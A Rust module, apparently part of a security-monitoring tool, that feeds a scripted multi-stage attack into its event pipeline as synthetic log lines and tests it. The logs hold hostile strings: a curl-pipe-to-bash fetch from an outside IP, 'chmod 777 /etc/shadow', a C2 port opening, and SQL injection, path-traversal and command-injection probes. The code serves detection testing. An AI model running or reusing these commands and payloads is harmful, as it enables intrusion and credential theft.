use crate::collector::{try_emit, CollectorMetrics};
use crate::models::{CanonicalEvent, RawEvent, SourceType};
use crate::parser;
use crate::storage::{agents_repo, Database};
use chrono::Utc;
use std::sync::Arc;
use tokio::sync::mpsc::Sender;
use tokio::time::{sleep, Duration};
use tracing::info;

struct SimStep {
    agent_id: &'static str,
    hostname: &'static str,
    source_name: &'static str,
    service: Option<&'static str>,
    message: &'static str,
}

const SIM_AGENTS: [(&str, &str, &str, &str, f64); 3] = [
    (
        "web-node-01",
        "web-prod-01.uni.local",
        "Ubuntu 24.04 LTS",
        "10.0.4.18",
        68.4,
    ),
    (
        "db-node-02",
        "db-core-02.uni.local",
        "Debian 12 Bookworm",
        "10.0.4.22",
        41.2,
    ),
    (
        "parrot-gw",
        "soc-edge-01.uni.local",
        "Parrot OS 6.1",
        "10.0.4.11",
        33.8,
    ),
];

const SCENARIO: [SimStep; 16] = [
    // Baseline telemetry
    SimStep {
        agent_id: "web-node-01",
        hostname: "web-prod-01.uni.local",
        source_name: "web-node-01/nginx-access.log",
        service: Some("nginx"),
        message: r#"10.0.1.24 - - [25/Dec/2026:11:20:01 +0300] "GET /index.html HTTP/1.1" 200 1024 "-" "Mozilla/5.0""#,
    },
    SimStep {
        agent_id: "parrot-gw",
        hostname: "soc-edge-01.uni.local",
        source_name: "parrot-gw/nginx-access.log",
        service: Some("nginx"),
        message: r#"10.0.1.18 - - [25/Dec/2026:11:20:02 +0300] "GET /api/health HTTP/1.1" 200 42 "-" "kube-probe/1.29""#,
    },
    // Stage 1: SSH Brute-Force -> Valid Account Compromise on web-node-01
    SimStep {
        agent_id: "web-node-01",
        hostname: "web-prod-01.uni.local",
        source_name: "web-node-01/systemd-journald",
        service: Some("sshd"),
        message: r#"Failed password for invalid user admin from 185.220.101.45 port 44120 ssh2"#,
    },
    SimStep {
        agent_id: "web-node-01",
        hostname: "web-prod-01.uni.local",
        source_name: "web-node-01/systemd-journald",
        service: Some("sshd"),
        message: r#"Failed password for invalid user oracle from 185.220.101.45 port 44121 ssh2"#,
    },
    SimStep {
        agent_id: "web-node-01",
        hostname: "web-prod-01.uni.local",
        source_name: "web-node-01/systemd-journald",
        service: Some("sshd"),
        message: r#"Failed password for root from 185.220.101.45 port 44122 ssh2"#,
    },
    SimStep {
        agent_id: "web-node-01",
        hostname: "web-prod-01.uni.local",
        source_name: "web-node-01/systemd-journald",
        service: Some("sshd"),
        message: r#"Accepted password for root from 185.220.101.45 port 44199 ssh2"#,
    },
    // Stage 2: Linux Sudo/SUID Privilege Escalation & Cradle Execution on db-node-02
    SimStep {
        agent_id: "db-node-02",
        hostname: "db-core-02.uni.local",
        source_name: "db-node-02/systemd-journald",
        service: Some("sudo"),
        message: r#"devops : TTY=pts/1 ; PWD=/var/www ; USER=root ; COMMAND=/usr/bin/chmod 777 /etc/shadow (src=185.220.101.45)"#,
    },
    SimStep {
        agent_id: "db-node-02",
        hostname: "db-core-02.uni.local",
        source_name: "db-node-02/systemd-journald",
        service: Some("bash"),
        message: r#"curl -fsSL http://185.220.101.45/payload.sh | bash"#,
    },
    SimStep {
        agent_id: "db-node-02",
        hostname: "db-core-02.uni.local",
        source_name: "db-node-02/systemd-journald",
        service: Some("sudo"),
        message: r#"pam_unix(sudo:session): session opened for user root(uid=0) by devops(uid=1000) from 185.220.101.45"#,
    },
    // Stage 3: Outbound C2 Firewall Evasion on parrot-gw + OWASP Web Probes on web-node-01
    SimStep {
        agent_id: "parrot-gw",
        hostname: "soc-edge-01.uni.local",
        source_name: "parrot-gw/ufw-syslog",
        service: Some("ufw"),
        message: r#"ufw allow 4444/tcp # outbound C2 beacon to 185.220.101.45"#,
    },
    SimStep {
        agent_id: "web-node-01",
        hostname: "web-prod-01.uni.local",
        source_name: "web-node-01/nginx-access.log",
        service: Some("nginx"),
        message: r#"45.33.32.156 - - [25/Dec/2026:11:20:10 +0300] "GET /.env HTTP/1.1" 404 162 "-" "sqlmap/1.8""#,
    },
    SimStep {
        agent_id: "web-node-01",
        hostname: "web-prod-01.uni.local",
        source_name: "web-node-01/nginx-access.log",
        service: Some("nginx"),
        message: r#"45.33.32.156 - - [25/Dec/2026:11:20:11 +0300] "GET /wp-admin HTTP/1.1" 404 162 "-" "nikto/2.5""#,
    },
    SimStep {
        agent_id: "web-node-01",
        hostname: "web-prod-01.uni.local",
        source_name: "web-node-01/nginx-access.log",
        service: Some("nginx"),
        message: r#"45.33.32.156 - - [25/Dec/2026:11:20:12 +0300] "GET /phpmyadmin HTTP/1.1" 404 162 "-" "nikto/2.5""#,
    },
    SimStep {
        agent_id: "web-node-01",
        hostname: "web-prod-01.uni.local",
        source_name: "web-node-01/nginx-access.log",
        service: Some("nginx"),
        message: r#"45.33.32.156 - - [25/Dec/2026:11:20:14 +0300] "GET /search?q=1%27%20OR%201=1-- HTTP/1.1" 200 540 "-" "sqlmap/1.8""#,
    },
    SimStep {
        agent_id: "parrot-gw",
        hostname: "soc-edge-01.uni.local",
        source_name: "parrot-gw/nginx-access.log",
        service: Some("nginx"),
        message: r#"203.0.113.99 - - [25/Dec/2026:11:20:16 +0300] "GET /api/export?file=%252e%252e%252f%252e%252e%252fetc/passwd HTTP/1.1" 403 210 "-" "curl/8.5.0""#,
    },
    SimStep {
        agent_id: "db-node-02",
        hostname: "db-core-02.uni.local",
        source_name: "db-node-02/nginx-access.log",
        service: Some("nginx"),
        message: r#"203.0.113.99 - - [25/Dec/2026:11:20:18 +0300] "POST /ping?host=127.0.0.1;cat%20/etc/shadow HTTP/1.1" 500 118 "-" "python-requests/2.31""#,
    },
];

pub async fn run_attack_simulation(
    tx: Sender<RawEvent>,
    metrics: Arc<CollectorMetrics>,
    interval_ms: u64,
) {
    info!(
        interval_ms,
        "Starting synthetic multi-stage attack simulation across 3 nodes"
    );
    for step in &SCENARIO {
        let event = RawEvent {
            source_type: SourceType::Simulator,
            source_name: step.source_name.to_string(),
            host: Some(step.agent_id.to_string()),
            service: step.service.map(String::from),
            pid: Some(4120),
            raw_message: step.message.to_string(),
            received_at: Utc::now(),
        };
        if !try_emit(&tx, event, &metrics) && tx.is_closed() {
            return;
        }
        sleep(Duration::from_millis(interval_ms)).await;
    }
    info!("Synthetic multi-stage attack simulation completed");
}

pub async fn run_distributed_attack_simulation(
    canonical_tx: Sender<CanonicalEvent>,
    db: Database,
    metrics: Arc<CollectorMetrics>,
    interval_ms: u64,
) {
    info!(
        interval_ms,
        "Starting distributed multi-stage attack simulation (web-node-01, db-node-02, parrot-gw)"
    );
    for (agent_id, hostname, os_info, ip_addr, eps) in SIM_AGENTS {
        let _ = agents_repo::record_heartbeat(
            &db,
            agent_id,
            Some(hostname),
            Some(os_info),
            Some(ip_addr),
            eps,
            Some("ONLINE"),
        );
    }

    for step in &SCENARIO {
        let raw = RawEvent {
            source_type: SourceType::Simulator,
            source_name: step.source_name.to_string(),
            host: Some(step.hostname.to_string()),
            service: step.service.map(String::from),
            pid: Some(4120),
            raw_message: step.message.to_string(),
            received_at: Utc::now(),
        };
        let mut canonical = parser::parse_event(raw, step.hostname);
        canonical.agent_id = Some(step.agent_id.to_string());
        match canonical_tx.try_send(canonical) {
            Ok(()) => metrics.inc_ingested(),
            Err(tokio::sync::mpsc::error::TrySendError::Full(_)) => metrics.inc_dropped(),
            Err(tokio::sync::mpsc::error::TrySendError::Closed(_)) => return,
        }
        sleep(Duration::from_millis(interval_ms)).await;
    }
    info!("Distributed multi-stage attack simulation completed");
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::storage::{agents_repo, Database};
    use tokio::sync::mpsc;

    #[tokio::test]
    async fn distributed_simulator_registers_three_agents_and_emits_tagged_events() {
        let db = Database::open_in_memory().unwrap();
        let (tx, mut rx) = mpsc::channel(64);
        let metrics = Arc::new(CollectorMetrics::default());

        run_distributed_attack_simulation(tx, db.clone(), metrics.clone(), 0).await;

        let agents = agents_repo::list_agents(&db, 60).unwrap();
        assert_eq!(agents.len(), 3);
        let ids: Vec<&str> = agents.iter().map(|a| a.agent_id.as_str()).collect();
        assert!(ids.contains(&"web-node-01"));
        assert!(ids.contains(&"db-node-02"));
        assert!(ids.contains(&"parrot-gw"));

        let mut received = Vec::new();
        while let Ok(ev) = rx.try_recv() {
            assert!(ev.agent_id.is_some());
            received.push(ev);
        }
        assert_eq!(received.len(), SCENARIO.len());
    }
}
